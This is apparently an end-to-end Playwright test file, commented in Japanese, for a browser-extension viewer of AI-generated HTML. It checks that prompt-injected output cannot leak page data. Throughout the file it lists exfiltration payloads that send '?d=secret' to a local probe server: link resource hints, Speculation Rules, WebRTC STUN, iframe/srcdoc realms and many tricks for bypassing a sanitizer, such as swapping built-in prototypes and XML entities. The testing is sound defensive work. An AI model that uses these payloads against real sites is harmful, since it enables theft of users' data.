// E2E: リソースヒントによる、外への通信（#4 の残り）。生成物（プロンプトインジェクションで書かされたもの）が、
// <link rel="preconnect|prefetch|prerender|modulepreload|preload|stylesheet"> で、ページ由来のデータを URL に載せて、
// 外のサーバーへ送れないことを、実 Chromium で確かめる。CSP の default-src 'none' は、fetch 系の読み込みを止めるが、
// preconnect（接続だけ）・dns-prefetch（名前の解決だけ）は、読み込みではないため、対象外かもしれない。そこで、実際に測る。
// 事前に: npm run build && npx playwright install chromium
//
// 外のサーバー（probe）は、接続の数と、要求の URL を数える。接続だけでも、データ（ホスト名・ポート・IP）は伝わる。
//   H. 生成物の <link>（HTML に書かれたもの）と、スクリプトが作った <link>
import dgram from "node:dgram";
import http from "node:http";
import { DESKTOP_LAUNCH, findViewerFrame, mockGemini, openSender, seedStorage, serveHtml, sleep, openArticlePage } from "./helpers/shared.mjs";
import { runSuite } from "./helpers/suite.mjs";
import { loadTsModule } from "../scripts/loadTs.mjs";

const { BLOCKED_TAG_NAMES, createLinkFilter } = await loadTsModule("src/viewer/linkFilter.ts");
const frameSelector = BLOCKED_TAG_NAMES.filter((name) => name !== "link").join(",");
const ARTICLE = `<!doctype html><html lang="ja"><head><title>t</title></head><body><main><h1>見出し</h1><p>${"これは検証用の本文です。".repeat(30)}</p></main></body></html>`;
// 外のサーバー。別のポート（＝別のオリジン）。接続の数と、要求を数える。
const probe = { connections: 0, requests: [] };
const probeServer = http.createServer((req, res) => {
  probe.requests.push(req.url);
  res.writeHead(200, { "content-type": "text/css", "access-control-allow-origin": "*" });
  res.end("");
});
probeServer.on("connection", () => void (probe.connections += 1));
const reset = () => {
  probe.connections = 0;
  probe.requests.length = 0;
};

// UDP の外のサーバー（WebRTC の STUN の確認用）。届いた、パケットの数を数える。
const udp = { packets: 0 };
const udpServer = dgram.createSocket("udp4");

function parseReport(report) {
  if (!report.startsWith("R:")) return null;
  try {
    return JSON.parse(report.slice(2));
  } catch {
    return null;
  }
}

udpServer.on("message", () => void (udp.packets += 1));
// 生成物。先頭の <head> に、ヒントを置く。<section> を 1 つ持つ（逐次の表示の経路を通す）。
const artifact = (head, script = "") =>
  `<!doctype html><html><head><title>t</title>${head}</head><body><main><section><h1 id="real">結果</h1></section></main>${script ? `<script>${script}</script>` : ""}</body></html>`;

// 生成物の <script> は、viewer が文書に書く前の取り除き（linkFilter.ts）で、書き換わってはならない。<link・<iframe
// などを文字列のまま書くと、実行される前に </**/link になり、実行時の守り（hints.ts）の検査が空振りする（#169）。
// '<' + 'link' のように分けて書く。書き換わる生成物は、差し替えの時点で失敗させる。
const mock = (sw, html) => {
  for (const [script] of html.matchAll(/<script\b[\s\S]*?<\/script>/g)) {
    const filtered = createLinkFilter().push(script);
    if (filtered !== script) {
      let at = 0;
      while (filtered[at] === script[at]) at += 1;
      throw new Error(`検査の <script> が、取り除きで書き換わります（#169）: ${script.slice(Math.max(0, at - 60), at + 40)}`);
    }
  }
  return mockGemini(sw, html);
};

// 生成物の中で使う部品。経路ごとに、実行の結果（"ok" か例外の名前）と、文書（shadows に積んだ Shadow Root を含む）に
// <link> が増えたか（"LINK"）を記録して、R: で返す。prerender は 1 文書で最初の 1 件しか出ないので、通信だけでは
// 2 件目以降の漏れを見落とす。
const ROUTE_HELPERS = `
  const shadows = [];
  const count = () => [document, ...shadows].reduce((n, root) => n + root.querySelectorAll("link").length, 0);
  const result = {};
  const attempt = (name, run) => {
    const before = count();
    try { run(); result[name] = "ok"; } catch (e) { result[name] = e.name; }
    if (count() > before) result[name] = "LINK";
  };
  const report = () => setTimeout(() => { document.title = "R:" + JSON.stringify({ result, links: count() }); }, 800);`;

// 経路の結果が、想定（既定は fallback。塞いで例外にする経路は、expected の例外の名前）と違うもの。<link> が入った
// 場合のほか、経路のコードそのものが例外で落ちた（守りを試せていない）場合も拾う。
const unexpectedRoutes = (result, expected, fallback = "ok") =>
  Object.entries(result).filter(([name, value]) => value !== (expected[name] ?? fallback)).map(([name, value]) => `${name}=${value}`);

let udpBound = false;
try {
  await new Promise((resolve, reject) => {
    probeServer.once("error", reject);
    probeServer.listen(0, "127.0.0.1", resolve);
  });
  const PROBE = `http://127.0.0.1:${probeServer.address().port}`;
  await new Promise((resolve, reject) => {
    udpServer.once("error", reject);
    udpServer.bind(0, "127.0.0.1", resolve);
  });
  udpBound = true;
  const UDP_PORT = udpServer.address().port;

  await runSuite("hints", { serve: serveHtml(ARTICLE), launch: DESKTOP_LAUNCH }, async ({ context, sw, id, check, url }) => {
    await seedStorage(sw);
    const { send } = await openSender(context, id);

    // 生成物を表示して、ヒントが働くのを待ち、外のサーバーに届いたものを返す。
    const trial = async (html, wait = 2500) => {
      reset();
      await mock(sw, html);
      const { page, tabId } = await openArticlePage(context, sw, url("/"));
      const started = await send({ type: "START", tabId });
      await sleep(wait);
      const viewer = findViewerFrame(page);
      const title = viewer ? await viewer.evaluate(() => document.title) : null;
      await send({ type: "RESTORE", tabId });
      await page.close();
      return { status: started.status, shown: !!viewer, title, connections: probe.connections, requests: [...probe.requests] };
    };

    // 対照: 何も置かない。外のサーバーに、何も届かない（測定が、他の通信を拾っていない）。
    {
      const r = await trial(artifact(""));
      check("H0: 何も置かないとき、外のサーバーへの接続も要求もない（測定の対照）", r.status === "done" && r.shown && r.connections === 0 && r.requests.length === 0, JSON.stringify(r));
    }

    // 対照: 実際に、外のサーバーへ届く通信（ページ自身の画像）が、測定で見えること（外の通信が、見落とされていない）。
    {
      reset();
      const page = await context.newPage();
      await page.goto(url("/"));
      await page.evaluate((target) => new Promise((resolve) => {
        const img = new Image();
        img.onload = img.onerror = resolve;
        img.src = `${target}/visible.png`;
      }), PROBE);
      check("H0: 測定は、外のサーバーへの通信を捉える（ページ自身の画像の要求）", probe.requests.some((u) => u.startsWith("/visible.png")) && probe.connections >= 1, JSON.stringify({ c: probe.connections, r: probe.requests }));
      await page.close();
    }

    const HINTS = {
      "preconnect": `<link rel="preconnect" href="${PROBE}/?d=secret">`,
      "preconnect（crossorigin）": `<link rel="preconnect" href="${PROBE}/?d=secret" crossorigin>`,
      "prefetch": `<link rel="prefetch" href="${PROBE}/prefetch?d=secret">`,
      "prerender": `<link rel="prerender" href="${PROBE}/prerender?d=secret">`,
      "modulepreload": `<link rel="modulepreload" href="${PROBE}/m.js?d=secret">`,
      "preload（style）": `<link rel="preload" as="style" href="${PROBE}/preload.css?d=secret">`,
      "preload（image）": `<link rel="preload" as="image" href="${PROBE}/preload.png?d=secret">`,
      "preload（fetch）": `<link rel="preload" as="fetch" crossorigin href="${PROBE}/preload.json?d=secret">`,
      "stylesheet": `<link rel="stylesheet" href="${PROBE}/s.css?d=secret">`,
      "icon": `<link rel="icon" href="${PROBE}/icon.png?d=secret">`,
      "Link ヘッダー相当（meta refresh ではない）の preconnect 複数": [1, 2, 3].map((n) => `<link rel="preconnect" href="${PROBE}/?n=${n}">`).join(""),
    };
    for (const [name, head] of Object.entries(HINTS)) {
      const r = await trial(artifact(head));
      check(`H: HTML の <link> ${name} で、外のサーバーに、接続も要求も届かない`, r.status === "done" && r.shown && r.connections === 0 && r.requests.length === 0, JSON.stringify(r));
    }

    // <link> 以外の、外への経路の実測。CSP が覆うもの（対照）と、覆わないかもしれないもの（Speculation Rules・WebRTC）。
    {
      const others = {
        "Speculation Rules（prerender・prefetch）": [artifact(`<script type="speculationrules">${JSON.stringify({ prerender: [{ urls: [`${PROBE}/spec-prerender?d=secret`] }], prefetch: [{ urls: [`${PROBE}/spec-prefetch?d=secret`] }] })}</script>`)],
        "CSP が覆う読み込み（img・svg image・CSS の url と @import・video の poster・object・embed）": [
          artifact(
            `<style>@import url("${PROBE}/import.css?d=secret"); body{background:url("${PROBE}/bg.png?d=secret")}</style>`,
            "",
          ).replace("<h1", `<img src="${PROBE}/img.png?d=secret"><svg><image href="${PROBE}/svg.png?d=secret"/></svg><video poster="${PROBE}/poster.png?d=secret"></video><object data="${PROBE}/obj?d=secret"></object><embed src="${PROBE}/embed?d=secret"><h1`),
        ],
      };
      for (const [name, [html]] of Object.entries(others)) {
        const r = await trial(html);
        check(`H: ${name}で、外のサーバーに、接続も要求も届かない`, r.status === "done" && r.shown && r.connections === 0 && r.requests.length === 0, JSON.stringify(r));
      }
    }

    // WebRTC（RTCPeerConnection）の STUN。CSP の connect-src の対象外。ホスト名・ポートに、データを載せて、外へ出せる。
    {
      udp.packets = 0;
      const script = `try { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${UDP_PORT}" }] }); pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o)); } catch (e) { document.title = "blocked:" + e.name; }`;
      const r = await trial(artifact("", script), 3500);
      console.log(`INFO  WebRTC（STUN）: 外の UDP サーバーに届いたパケット = ${udp.packets}`);
      const blocked = r.title === "blocked:ReferenceError" || r.title === "blocked:TypeError";
      check("H: WebRTC の生成が拒否され、STUN パケットが届かない",
        r.status === "done" && r.shown && blocked && udp.packets === 0,
        JSON.stringify({ ...r, packets: udp.packets }));
    }

    // 新しい実行環境（iframe の window）を作れるか。作れれば、そこでは、こちらが消した RTCPeerConnection も、使える（迂回）。
    {
      udp.packets = 0;
      await mock(sw, artifact("", `
        const report = {};
        try {
          const f = document.createElement("iframe");
          document.body.append(f);
          const w = f.contentWindow;
          report.frame = !!w;
          report.rtc = !!(w && w.RTCPeerConnection);
          if (w && w.RTCPeerConnection) {
            const pc = new w.RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${UDP_PORT}" }] });
            pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o));
          }
        } catch (e) { report.error = e.name; }
        document.title = "R:" + JSON.stringify(report);`));
      const { page, tabId } = await openArticlePage(context, sw, url("/"));
      await send({ type: "START", tabId });
      await sleep(3500);
      const viewer = findViewerFrame(page);
      const report = viewer ? await viewer.evaluate(() => document.title) : "（viewer なし）";
      console.log(`INFO  about:blank の iframe（新しい実行環境）: ${report} / 外の UDP サーバーに届いたパケット = ${udp.packets}`);
      const parsed = parseReport(report);
      check("H: 新しい実行環境（about:blank の iframe）を作れず、その RTCPeerConnection は使えない（iframe は span に置き換わる。#84）", !!parsed && parsed.frame === false && parsed.rtc === false && udp.packets === 0, report);
      await send({ type: "RESTORE", tabId });
      await page.close();
    }

    // 新しい window（別の実行環境）を作る経路（#84）。作れれば、そこでは、消した API も、足した見張りも、効かない。
    // 子の文書は、sandbox のため、viewer とは別の不透明なオリジンになりうる。そのとき、viewer の側から子の window の
    // RTCPeerConnection を読むと、読み込まれたかに関係なく SecurityError になり、以前の検査は、必ず合格していた。
    // そこで、① フレームを作る要素が、文書に 1 つも入らないこと（変更前のビルドでは入る）、② 子の文書の中に書いた
    // prerender・STUN が、外のサーバーに届かないこと、の 2 つを確かめる。
    {
      udp.packets = 0;
      reset();
      // 子の文書の HTML。生成物のスクリプトの中では、< を [LT] にして運び、実行時に戻す（スクリプトの中の <link は、
      // viewer の取り除きで </**/link になり、変更前のビルドでも、子の文書で <link> にならないため）。
      const child = (name) => `<link rel=prerender href='${PROBE}/srcdoc-${name}?d=secret'><script>try { const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${UDP_PORT}' }] }); pc.createDataChannel('x'); pc.createOffer().then((o) => pc.setLocalDescription(o)); } catch (e) {}</script>`;
      await mock(sw, artifact("", `
        const child = ${JSON.stringify(child("script").replaceAll("<", "[LT]"))}.replaceAll("[LT]", "<");
        const routes = {
          srcdoc: () => { const f = document.createElement("iframe"); f.srcdoc = child; document.body.append(f); return f; },
          "setAttribute(srcdoc)": () => { const f = document.createElement("iframe"); f.setAttribute("srcdoc", child); document.body.append(f); return f; },
          "innerHTML（srcdoc）": () => { const d = document.createElement("div"); d.innerHTML = '<' + 'iframe srcdoc="' + child.replace(/&/g, "&amp;").replace(/"/g, "&quot;").replace(/</g, "&lt;") + '"></iframe>'; document.body.append(d); return d.firstElementChild; },
          javascript: () => { const f = document.createElement("iframe"); f.src = "javascript:void 0"; document.body.append(f); return f; },
          data: () => { const f = document.createElement("iframe"); f.src = "data:text/html,<p>x</p>"; document.body.append(f); return f; },
          frame: () => { const f = document.createElement("frame"); document.body.append(f); return f; },
          object: () => { const o = document.createElement("object"); o.data = "about:blank"; document.body.append(o); return o; },
          embed: () => { const e = document.createElement("embed"); e.src = "about:blank"; document.body.append(e); return e; },
        };
        const result = {};
        for (const [name, make] of Object.entries(routes)) {
          try { const el = make(); result[name] = el && el.contentWindow ? "window あり" : "window なし"; } catch (e) { result[name] = e.name; }
        }
        setTimeout(() => { document.title = "R:" + JSON.stringify({ result, frames: document.querySelectorAll("${frameSelector}").length }); }, 800);`)
        // 生成物の HTML に書いた srcdoc（文字参照の <link> は、viewer の文字列の検査では <link> に見えない）
        .replace("<h1", `<iframe srcdoc="&lt;link rel=prerender href='${PROBE}/srcdoc-html?d=secret'&gt;"></iframe><h1`));
      const { page, tabId } = await openArticlePage(context, sw, url("/"));
      await send({ type: "START", tabId });
      await sleep(4000);
      const viewer = findViewerFrame(page);
      const report = viewer ? await viewer.evaluate(() => document.title) : "（viewer なし）";
      console.log(`INFO  新しい window を作る経路ごとの結果: ${report} / 要求=${JSON.stringify(probe.requests)} / UDP=${udp.packets}`);
      const parsed = parseReport(report);
      const unexpected = parsed?.result ? unexpectedRoutes(parsed.result, { "setAttribute(srcdoc)": "NotSupportedError" }, "window なし") : ["（結果なし）"];
      check("H: 新しい window を作る経路（HTML の srcdoc・スクリプトの srcdoc・setAttribute・innerHTML・javascript:・data:・frame・object・embed）で、フレームを作る要素が、文書に入らない（#84）", !!parsed && parsed.frames === 0 && unexpected.length === 0, JSON.stringify({ unexpected, frames: parsed?.frames }));
      check("H: srcdoc の文書の中に書いた prerender・STUN が、外のサーバーに届かない（#84）", probe.requests.length === 0 && probe.connections === 0 && udp.packets === 0, JSON.stringify({ connections: probe.connections, requests: probe.requests, udp: udp.packets }));
      await send({ type: "RESTORE", tabId });
      await page.close();
    }

    // 書き込みをまたぐ <link>（閉じていない <link を、次の書き込みで閉じる）。書き込みごとに調べると、すり抜ける。
    {
      // (1) 生成物の HTML: 属性の値に </section> を入れて、表示の単位（書き込み）を、タグの途中で分ける。
      const split = `<!doctype html><html><head><title>t</title></head><body><main><section><h1 id="real">結果</h1><link rel="prerender" href="${PROBE}/split-section?d=</section><section><p>続き</p>">`
        + `</section></main></body></html>`;
      const r1 = await trial(split);
      check("H: タグの途中（属性の値の中の </section>）で、表示の単位が分かれても、<link> は、取り除かれる", r1.status === "done" && r1.shown && r1.connections === 0 && r1.requests.length === 0, JSON.stringify(r1));

      // (2) 生成物のスクリプト: document.write を 2 回に分けて、1 つの <link> にする。
      const r2 = await trial(artifact("", `document.write('<' + 'link rel="prerender" href="${PROBE}/split-write?d='); document.write('secret">');`));
      check("H: スクリプトの document.write を 2 回に分けて、1 つの <link> にしても、取り除かれる", r2.status === "done" && r2.shown && r2.connections === 0 && r2.requests.length === 0, JSON.stringify(r2));
    }

    // スクリプトが <link> を作る、あらゆる経路（rel="prerender"。要求の URL まで届くので、いちばん重い）。どれも、足せない。
    {
      const ROUTES = `${ROUTE_HELPERS}
        const U = (name) => ${JSON.stringify(PROBE)} + "/route-" + name + "?d=secret";
        const tag = (name) => '<' + 'link rel="prerender" href="' + U(name) + '">';
        attempt("createElement", () => { const l = document.createElement("link"); l.rel = "prerender"; l.href = U("createElement"); document.head.append(l); });
        attempt("createElement（大文字）", () => { const l = document.createElement("LINK"); l.setAttribute("rel", "prerender"); l.setAttribute("href", U("createElementUpper")); document.head.append(l); });
        attempt("createElementNS", () => { const l = document.createElementNS("http://www.w3.org/1999/xhtml", "link"); l.setAttribute("rel", "prerender"); l.setAttribute("href", U("createElementNS")); document.head.append(l); });
        attempt("innerHTML", () => { const d = document.createElement("div"); d.innerHTML = tag("innerHTML"); document.body.append(d); });
        attempt("outerHTML", () => { const d = document.createElement("div"); document.body.append(d); d.outerHTML = tag("outerHTML"); });
        attempt("insertAdjacentHTML", () => { document.body.insertAdjacentHTML("beforeend", tag("insertAdjacentHTML")); });
        attempt("template", () => { const t = document.createElement("template"); t.innerHTML = tag("template"); document.body.append(t.content); });
        attempt("createContextualFragment", () => { document.body.append(document.createRange().createContextualFragment(tag("contextual"))); });
        attempt("DOMParser（html）", () => { const d = new DOMParser().parseFromString("<!doctype html><html><head>" + tag("domparser") + "</head></html>", "text/html"); for (const l of d.querySelectorAll("link")) document.head.append(l); });
        attempt("DOMParser（xml）", () => { const d = new DOMParser().parseFromString('<root xmlns="http://www.w3.org/1999/xhtml">' + tag("domparserxml") + "</root>", "application/xhtml+xml"); for (const l of d.getElementsByTagName("link")) document.head.append(document.importNode(l, true)); });
        attempt("setHTMLUnsafe", () => { const d = document.createElement("div"); d.setHTMLUnsafe(tag("setHTMLUnsafe")); document.body.append(d); });
        attempt("parseHTMLUnsafe", () => { const d = Document.parseHTMLUnsafe("<head>" + tag("parseHTMLUnsafe") + "</head>"); for (const l of d.querySelectorAll("link")) document.head.append(l); });
        attempt("shadow innerHTML", () => { const d = document.createElement("div"); document.body.append(d); const root = d.attachShadow({ mode: "open" }); shadows.push(root); root.innerHTML = tag("shadow"); });
        attempt("customElements（extends: link）", () => { customElements.define("x-link", class extends HTMLLinkElement {}, { extends: "link" }); const l = document.createElement("link", { is: "x-link" }); l.rel = "prerender"; l.href = U("custom"); document.head.append(l); });
        attempt("document.write", () => { document.write(tag("write")); });
        report();`;
      reset();
      await mock(sw, artifact("", ROUTES));
      const { page, tabId } = await openArticlePage(context, sw, url("/"));
      await send({ type: "START", tabId });
      await sleep(3500);
      const viewer = findViewerFrame(page);
      const report = viewer ? await viewer.evaluate(() => document.title) : "（viewer なし）";
      console.log(`INFO  <link> を作る経路ごとの結果: ${report}`);
      const parsed = parseReport(report);
      const unexpected = parsed?.result ? unexpectedRoutes(parsed.result, { "DOMParser（xml）": "NotSupportedError", "customElements（extends: link）": "NotSupportedError" }) : ["（結果なし）"];
      check("H: <link> を作る経路が、どれも想定どおりに実行され、文書に <link> が入らない", !!parsed && unexpected.length === 0 && parsed.links === 0, JSON.stringify({ unexpected, links: parsed?.links }));
      check("H: <link> を作るあらゆる経路（createElement・innerHTML・outerHTML・insertAdjacentHTML・template・DOMParser・setHTMLUnsafe・shadow・customElements・document.write ほか）で、prerender の要求も接続も、外のサーバーに届かない", probe.requests.length === 0 && probe.connections === 0, JSON.stringify({ connections: probe.connections, requests: probe.requests }));
      await send({ type: "RESTORE", tabId });
      await page.close();
    }

    // 実行時に、スクリプトが作った <link>（HTML の文字列の検査では、止められない経路）
    const SCRIPT_HINTS = ["preconnect", "prefetch", "prerender", "modulepreload", "dns-prefetch"];
    {
      const script = `for (const rel of ${JSON.stringify(SCRIPT_HINTS)}) { const l = document.createElement("link"); l.rel = rel; l.href = ${JSON.stringify(PROBE)} + "/js-" + rel + "?d=secret"; document.head.append(l); }`;
      const r = await trial(artifact("", script));
      check("H: スクリプトが作った <link>（preconnect・prefetch・prerender・modulepreload・dns-prefetch）で、外のサーバーに、接続も要求も届かない", r.status === "done" && r.shown && r.connections === 0 && r.requests.length === 0, JSON.stringify(r));
    }

    // 取り除いた後に、つながってできる <link>（#40）。生成物の HTML の経路。prerender は、1 つの文書で、最初の 1 件しか
    // 出ないので、1 つずつ試す。
    for (const [name, head] of Object.entries({
      "<<link>link …>": `<<link>link rel="prerender" href="${PROBE}/p40-lt?d=secret">`,
      "<l<link>ink …>": `<l<link>ink rel="prerender" href="${PROBE}/p40-l?d=secret">`,
      "<<link rel=a>link …>": `<<link rel=a>link rel="prerender" href="${PROBE}/p40-attr?d=secret">`,
    })) {
      const r = await trial(artifact(head));
      check(`H: 取り除いた後に、つながってできる <link>（#40。生成物の HTML の ${name}）で、外のサーバーに、要求が届かない`, r.status === "done" && r.shown && r.requests.length === 0, JSON.stringify(r));
    }

    // 守りの処理（hints.ts）そのものの迂回（#4・#40）。生成物は、viewer と同じ Realm で動き、組み込みを差し替えられる。
    // 変更前のビルドでは、どれも、外のサーバーに、prerender の要求が届いた（経路ごとに、別の文書で試して確かめた）。
    // ここでは、1 つの文書で、すべてを試す。prerender は、最初の 1 件しか出ないので、通信に加えて、経路ごとに、
    // 文書に入った <link> の数を数える（経路の後で、差し替えた組み込みは、元に戻す）。
    {
      const BYPASS = `${ROUTE_HELPERS}
        const U = (name) => ${JSON.stringify(PROBE)} + "/bypass-" + name + "?d=secret";
        const tag = (name) => '<' + 'link rel="prerender" href="' + U(name) + '">';
        const NS = "http://www.w3.org/1999/xhtml";
        const swap = (proto, key, value, run) => { const saved = proto[key]; proto[key] = value; try { return run(); } finally { proto[key] = saved; } };
        attempt("Function.prototype.call で元の setter を盗む", () => {
          const apply = Reflect.apply; let grabbed = null;
          const d = document.createElement("div");
          swap(Function.prototype, "call", function (t, ...a) { if (!grabbed && t === d) grabbed = this; return apply(this, t, a); }, () => { d.innerHTML = "<b>x</b>"; });
          if (grabbed) apply(grabbed, d, [tag("call")]);
          document.body.append(d);
        });
        attempt("String.prototype.toLowerCase", () => { const l = swap(String.prototype, "toLowerCase", () => "nope", () => document.createElement("link")); l.setAttribute("rel", "prerender"); l.setAttribute("href", U("lower")); document.head.append(l); });
        attempt("String.prototype.indexOf", () => { const d = document.createElement("div"); swap(String.prototype, "indexOf", () => -1, () => { d.innerHTML = tag("indexof"); }); document.body.append(d); });
        attempt("RegExp.prototype.test", () => { const d = document.createElement("div"); swap(RegExp.prototype, "test", () => true, () => { d.innerHTML = tag("test"); }); document.body.append(d); });
        attempt("createElement の二度読み", () => { let n = 0; const l = document.createElement({ toString() { return n++ ? "link" : "span"; } }); l.setAttribute("rel", "prerender"); l.setAttribute("href", U("twice")); document.head.append(l); });
        attempt("createElementNS の二度読み", () => { let n = 0; const l = document.createElementNS({ toString() { return n++ ? "x" : NS; } }, "link"); l.setAttribute("rel", "prerender"); l.setAttribute("href", U("twicens")); document.head.append(l); });
        attempt("customElements.define の二度読み", () => { let n = 0; customElements.define("x-twice", class extends HTMLLinkElement {}, { get extends() { return n++ ? "link" : "span"; } }); const C = customElements.get("x-twice"); const l = new C(); l.rel = "prerender"; l.href = U("define"); document.head.append(l); });
        attempt("DOMParser（XML・接頭辞）", () => { const x = new DOMParser().parseFromString('<r xmlns:h="' + NS + '"><' + 'h:link rel="prerender" href="' + U("xmlprefix") + '"/></r>', "application/xml"); document.head.append(document.importNode(x.documentElement.firstChild, true)); });
        attempt("DOMParser（XML・実体参照）", () => { const x = new DOMParser().parseFromString('<!DOCTYPE r [<!ENTITY e "&#60;link xmlns=\\'' + NS + '\\' rel=\\'prerender\\' href=\\'' + U("entity") + '\\'/>">]><r>&e;</r>', "application/xml"); document.head.append(document.importNode(x.documentElement.firstChild, true)); });
        attempt("createDocument(XHTML, link)", () => { const l = document.implementation.createDocument(NS, "link").documentElement; l.setAttribute("rel", "prerender"); l.setAttribute("href", U("createdoc")); document.head.append(document.adoptNode(l)); });
        attempt("XML の要素の innerHTML（接頭辞）", () => { const x = document.implementation.createDocument(null, "r"); x.documentElement.innerHTML = '<' + 'h:link xmlns:h="' + NS + '" rel="prerender" href="' + U("xmlinner") + '"/>'; document.head.append(document.adoptNode(x.documentElement.firstChild)); });
        attempt("appendHTMLUnsafe", () => { document.head.appendHTMLUnsafe(tag("append")); });
        attempt("beforeHTMLUnsafe", () => { document.getElementById("real").beforeHTMLUnsafe(tag("before")); });
        attempt("streamAppendHTMLUnsafe", () => { const w = document.head.streamAppendHTMLUnsafe().getWriter(); void w.write(tag("stream")); void w.close(); });
        attempt("innerHTML で、取り除いた後に連結（#40）", () => { const d = document.createElement("div"); d.innerHTML = '<<' + 'link>link rel="prerender" href="' + U("p40inner") + '">'; document.body.append(d); });
        attempt("document.write を 2 回に分けて、取り除いた後に連結（#40）", () => { document.write("<"); document.write('<' + 'link>link rel="prerender" href="' + U("p40write") + '">'); });
        report();`;
      reset();
      await mock(sw, artifact("", BYPASS));
      const { page, tabId } = await openArticlePage(context, sw, url("/"));
      await send({ type: "START", tabId });
      await sleep(4000);
      const viewer = findViewerFrame(page);
      const report = viewer ? await viewer.evaluate(() => document.title) : "（viewer なし）";
      console.log(`INFO  守りの処理の迂回の経路ごとの結果: ${report}`);
      const parsed = parseReport(report);
      const unexpected = parsed?.result ? unexpectedRoutes(parsed.result, {
        "customElements.define の二度読み": "TypeError",
        "DOMParser（XML・接頭辞）": "NotSupportedError",
        "DOMParser（XML・実体参照）": "NotSupportedError",
        "streamAppendHTMLUnsafe": "NotSupportedError",
      }) : ["（結果なし）"];
      check("H: 守りの処理の迂回（組み込みの差し替え・値の二度読み・XML・appendHTMLUnsafe などの新しい API・#40 の連結）が、想定どおりに実行され、文書に <link> が入らない", !!parsed && unexpected.length === 0 && parsed.links === 0, JSON.stringify({ unexpected, links: parsed?.links }));
      check("H: 守りの処理の迂回で、外のサーバーに、prerender の要求も接続も届かない", probe.requests.length === 0 && probe.connections === 0, JSON.stringify({ connections: probe.connections, requests: probe.requests }));
      await send({ type: "RESTORE", tabId });
      await page.close();
    }
  });
} finally {
  if (probeServer.listening) {
    probeServer.closeAllConnections?.();
    await new Promise((resolve) => probeServer.close(resolve));
  }
  if (udpBound) await new Promise((resolve) => udpServer.close(resolve));
}
